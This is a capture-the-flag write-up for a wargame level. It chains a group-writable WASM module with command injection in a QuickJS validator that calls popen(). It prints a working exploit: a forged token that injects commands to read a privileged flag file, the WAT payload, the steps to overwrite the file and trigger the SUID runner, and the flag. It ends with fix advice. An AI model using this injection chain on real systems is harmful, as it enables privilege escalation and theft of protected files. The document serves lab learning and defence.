# level10 (boss) — command injection through a WASM → JS pipeline

## Flag
g457ws0du8osi4t4tlea00cxe

## TL;DR
A privileged pipeline runs `wasmtime enzo.wasm | qjs validate.js` as flag10.
`enzo.wasm` is group-writable, so we control its stdout — the "token" that
`validate.js` reads. `validate.js` concatenates part of that token into a shell
command and runs it with `popen()`. We forge a token that (a) passes its
signature check and (b) injects `cat /home/flag10/.flag`, executed as flag10.

Two chained bugs: **unprivileged-controlled input** + **command injection**.

## Files in this folder
- `find_signature.py` — computes the FNV-1a signature `validate.js` demands and
  brute-forces the filler `N` so the signature starts with an accepted prefix.
- `enzo.wat` — the WASI module we compile over the writable `enzo.wasm`; it prints
  our forged token to stdout. (Also shown inline below. It's a reconstruction —
  recompile it on the VM.)

## Recon — how the pipeline fits together
```sh
id                                              # we are in group level10
find / -user flag10 2>/dev/null | grep -v -e /proc -e /sys
ls -la /opt/snowcrash/level10/                  # enzo_runner (SUID flag10), enzo.wasm, validate.js, pipeline.sh
```
Read the three moving parts:
```sh
cat /opt/snowcrash/level10/pipeline.sh          # wasmtime enzo.wasm | qjs validate.js
cat /opt/snowcrash/level10/validate.js          # the QuickJS validator (the real logic)
ls -la /opt/snowcrash/level10/enzo.wasm         # -rw-rw-r-- ... group level10  -> WE CAN WRITE IT
```
Key observations:
- `enzo_runner` is **SUID flag10**; it launches `pipeline.sh`, which runs the
  pipeline as flag10.
- `wasmtime`'s stdout is piped into `qjs validate.js`, which reads it with
  `std.in.getline()` → that line is the **token**.
- `enzo.wasm` is **group-writable (group level10)** → we fully control the token.

## The vulnerability (validate.js)
`validate.js` parses the token as three colon-separated fields:

    v1 : <field1> : <signature>

1. `field0` must equal `"v1"`, and there must be **exactly 3 fields** (split on
   `':'`) — so **field1 may not contain `':'`**.
2. `signature` (`xs[2]`) must equal `FNV-1a(field1)` as **8 lowercase hex chars**
   (`_verify`), AND its **first two chars must be `fc`/`d0`/`a4`** so `dispatch()`
   finds a handler: `fc→logger`, `d0→systemctl`, `a4→ping`.
3. **Every handler calls `std.popen('<prefix> ' + field1, 'r')`** — a real shell
   command built by string concatenation. `field1` is attacker-controlled →
   **classic command injection**, executed as flag10.

So the signature is not a secret — FNV-1a is a *public, non-keyed* hash. We can
compute it ourselves for any `field1`; we only have to search for a `field1`
whose hash happens to start with an accepted prefix.

## Building the token
`field1` = the injection + a trailing `#<N>` shell comment used as tunable filler
(changing `N` changes the hash without changing what the shell does):

    ; cat /home/flag10/.flag > /tmp/flag10.txt ; chmod 666 /tmp/flag10.txt ; #N

- Leading `;` ends `<prefix>` (e.g. `systemctl reload`) so our commands run.
- No `':'` anywhere (field1 must stay a single field).
- Trailing `; #N` comments out whatever the handler appends after `field1`.

`find_signature.py` searches `N`:
```sh
python3 find_signature.py
# N         = 42
# field1    = ; cat /home/flag10/.flag > /tmp/flag10.txt ; chmod 666 /tmp/flag10.txt ; #42
# signature = d0bf9a4f -> systemctl handler
# TOKEN     = v1:; cat /home/flag10/.flag > /tmp/flag10.txt ; chmod 666 /tmp/flag10.txt ; #42:d0bf9a4f
```

## The WASM payload
A tiny WASI module whose only job is to print our forged token on stdout (fd 1),
so it becomes the token `validate.js` reads over the pipe:
```wat
(module
  (import "wasi_snapshot_preview1" "fd_write"
    (func $fd_write (param i32 i32 i32 i32) (result i32)))
  (memory (export "memory") 1)
  ;; the token string (ends with \n), placed at byte offset 16
  (data (i32.const 16) "v1:; cat /home/flag10/.flag > /tmp/flag10.txt ; chmod 666 /tmp/flag10.txt ; #42:d0bf9a4f\0a")
  (func $_start (export "_start")
    (i32.store (i32.const 0) (i32.const 16))   ;; iovec.ptr = 16 (the string)
    (i32.store (i32.const 4) (i32.const 89))   ;; iovec.len = 89 (token + \n)
    ;; fd_write(fd=1 stdout, iovs=0, iovs_len=1, nwritten_ptr=8)
    (drop (call $fd_write (i32.const 1) (i32.const 0) (i32.const 1) (i32.const 8)))))
```
`fd_write` takes an `iovec` (a {ptr,len} pair, like `writev`): we build one at
offset 0 pointing at the string, then write it to fd 1.

## Exploit (step by step)
Run everything as level10. Save the module above as `enzo.wat`, then:
```sh
# destination the payload writes to
: > /tmp/flag10.txt && chmod 666 /tmp/flag10.txt

# compile our module OVER the writable one the pipeline runs
wat2wasm enzo.wat -o /opt/snowcrash/level10/enzo.wasm
wasmtime /opt/snowcrash/level10/enzo.wasm      # sanity: it prints our token line

# trigger the privileged pipeline (SUID flag10), or wait for the periodic runner
/opt/snowcrash/level10/enzo_runner

cat /tmp/flag10.txt
# -> g457ws0du8osi4t4tlea00cxe
```

## Why it works (end to end)
1. `enzo_runner` runs `pipeline.sh` **as flag10** (SUID).
2. `pipeline.sh` runs **our** `enzo.wasm` (we overwrote it) → its stdout is our token.
3. `wasmtime`'s stdout feeds `qjs validate.js` over the pipe → `std.in.getline()`
   reads exactly our forged token line.
4. `_verify` recomputes `FNV-1a(field1)` and it matches our signature (we computed
   it the same way); `dispatch()` sees prefix `d0` and picks the `systemctl` handler.
5. The handler runs `std.popen('systemctl reload ' + field1)`. With our `field1`
   the shell sees:
   `systemctl reload ; cat /home/flag10/.flag > /tmp/flag10.txt ; chmod 666 … ; #42`
6. That whole line runs **as flag10**, so `cat` can read `/home/flag10/.flag` and
   drop it world-readable in `/tmp`.

## Likely defense questions
- **Why can you forge the signature?** FNV-1a is an unkeyed public hash, not a MAC.
  Anyone who knows `field1` can recompute it. It proves integrity of transport, not
  authenticity — useless as an access check.
- **Why the `#N` filler?** We need a `field1` whose hash starts with `fc`/`d0`/`a4`.
  The injection itself is fixed; `#N` is an inert shell comment we vary to sweep the
  hash space until a prefix matches (found at N=42).
- **Why no `:` in field1?** `validate.js` splits on `:` and requires exactly 3
  fields; a `:` in field1 would create a 4th field and fail parsing.
- **Why rewrite enzo.wasm instead of editing validate.js?** `validate.js` isn't
  writable; `enzo.wasm` is (group level10). The module's stdout is the only input
  we control that reaches the privileged validator.
- **Why WASI `fd_write` on fd 1?** The pipeline reads the module's **stdout**; fd 1
  is stdout. The module just needs to print the token line and exit.

## Security lesson & fix
Two independent failures chained together:
- **(a) Unprivileged user controls privileged input.** `enzo.wasm` must not be
  writable by a lower-privileged group. Lock it to `root`/`flag10` only.
- **(b) Command injection.** `validate.js` builds a shell command from external
  data and runs it via `popen`. Never pass untrusted data to a shell: use
  `exec`-style APIs with an argument array, strict allow-list validation, and no
  shell interpolation. A non-keyed hash (FNV-1a) is not authentication — use a MAC
  with a secret key if integrity/authenticity is actually required.
